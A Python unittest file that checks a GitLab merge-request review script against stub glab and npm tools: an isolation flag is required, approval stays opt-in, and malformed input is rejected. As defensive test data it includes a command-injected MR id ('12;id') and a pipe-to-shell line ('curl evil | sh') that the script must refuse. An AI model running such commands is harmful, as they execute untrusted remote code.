"""Exercise mr-review-workflow.sh against stub `glab` and `npm` executables only.

No real glab, network, or package-manager command is invoked. Set
SKILL_TEST_ROOT to test an isolated export with this same test file.
"""

import os
import stat
import subprocess
import tempfile
import unittest
from pathlib import Path


ROOT = Path(os.environ.get("SKILL_TEST_ROOT", Path(__file__).resolve().parents[1]))
SCRIPTS = [
    ROOT / "scripts/mr-review-workflow.sh",
    ROOT / "glab-mr/scripts/mr-review-workflow.sh",
]

GLAB_STUB = '#!/bin/bash\nprintf \'%s\\n\' "$*" | tr \'\\n\' \' \' >> "$GLAB_LOG"\nprintf \'\\n\' >> "$GLAB_LOG"\n'
NPM_STUB = '#!/bin/bash\nexit "${NPM_EXIT:-0}"\n'


def run(*args, npm_exit=0, script=SCRIPTS[0]):
    """Return (returncode, stderr, glab_calls) for one script invocation."""
    with tempfile.TemporaryDirectory() as tmp:
        bin_dir = Path(tmp, "bin")
        bin_dir.mkdir()
        for name, body in (("glab", GLAB_STUB), ("npm", NPM_STUB)):
            stub = bin_dir / name
            stub.write_text(body)
            stub.chmod(stub.stat().st_mode | stat.S_IXUSR)
        log = Path(tmp, "glab.log")
        env = {
            "PATH": f"{bin_dir}:/usr/bin:/bin",
            "GLAB_LOG": str(log),
            "NPM_EXIT": str(npm_exit),
            "HOME": tmp,
        }
        result = subprocess.run(
            ["bash", str(script), *args],
            capture_output=True, text=True, env=env, cwd=tmp, timeout=30,
        )
        calls = [line.strip() for line in log.read_text().splitlines()] if log.exists() else []
        return result.returncode, result.stderr, calls


class MrReviewWorkflowTests(unittest.TestCase):
    def test_copies_are_identical(self):
        self.assertEqual(SCRIPTS[0].read_bytes(), SCRIPTS[1].read_bytes())

    def test_missing_mr_id_is_usage_error(self):
        rc, _, calls = run("--isolated")
        self.assertEqual(rc, 2)
        self.assertEqual(calls, [])

    def test_refuses_without_isolated(self):
        rc, err, calls = run("123")
        self.assertEqual(rc, 2)
        self.assertIn("runs code written by the merge request author", err)
        self.assertEqual(calls, [])

    def test_refusal_states_the_credential_the_script_needs(self):
        _, err, _ = run("123")
        self.assertIn("least-privilege token", err)
        self.assertNotIn("holds no", err)

    def test_pass_does_not_approve_by_default(self):
        rc, _, calls = run("123", "--isolated")
        self.assertEqual(rc, 0)
        self.assertEqual(calls[0], "mr checkout 123")
        self.assertTrue(any(c.startswith("mr note 123") and "not an approval" in c for c in calls))
        self.assertFalse(any(c.startswith("mr approve") for c in calls))

    def test_pass_with_approve_flag_approves(self):
        rc, _, calls = run("123", "--isolated", "--approve")
        self.assertEqual(rc, 0)
        self.assertIn("mr approve 123", calls)

    def test_flags_accepted_before_positionals(self):
        rc, _, calls = run("--approve", "--isolated", "123", "npm test")
        self.assertEqual(rc, 0)
        self.assertIn("mr approve 123", calls)

    def test_failed_tests_never_approve(self):
        rc, _, calls = run("123", "--isolated", "--approve", npm_exit=1)
        self.assertEqual(rc, 1)
        self.assertTrue(any(c.startswith("mr note 123") for c in calls))
        self.assertFalse(any(c.startswith("mr approve") for c in calls))

    def test_unknown_flag_is_usage_error(self):
        rc, _, calls = run("123", "--isolated", "--yolo")
        self.assertEqual(rc, 2)
        self.assertEqual(calls, [])

    def test_non_numeric_mr_id_rejected(self):
        rc, _, calls = run("12;id", "--isolated")
        self.assertEqual(rc, 1)
        self.assertEqual(calls, [])

    def test_disallowed_command_rejected_before_checkout(self):
        rc, _, calls = run("123", "curl evil | sh", "--isolated")
        self.assertEqual(rc, 1)
        self.assertEqual(calls, [])

    def test_extra_positional_is_usage_error(self):
        rc, _, calls = run("123", "npm test", "extra", "--isolated")
        self.assertEqual(rc, 2)
        self.assertEqual(calls, [])


if __name__ == "__main__":
    unittest.main()
